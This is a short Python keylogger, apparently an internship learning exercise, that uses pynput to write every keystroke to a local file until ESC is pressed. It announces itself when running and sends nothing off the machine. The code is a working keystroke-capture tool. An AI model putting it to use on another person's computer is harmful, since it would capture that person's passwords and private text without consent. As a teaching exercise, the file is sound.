# simple_keylogger.py
# PRODIGY INFOTECH Internship Task - Simple Keylogger
# ⚠️ For Educational & Learning Use Only ⚠️

from pynput import keyboard

# File to store logs
log_file = "key_log.txt"

def on_press(key):
    try:
        # Normal keys
        with open(log_file, "a") as f:
            f.write(key.char)
    except AttributeError:
        # Special keys
        with open(log_file, "a") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            else:
                f.write(f" [{key}] ")

def on_release(key):
    # Stop logging when ESC is pressed
    if key == keyboard.Key.esc:
        return False

print("=== Simple Keylogger Running ===")
print("🔴 Press ESC to stop...")

# Start listening
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
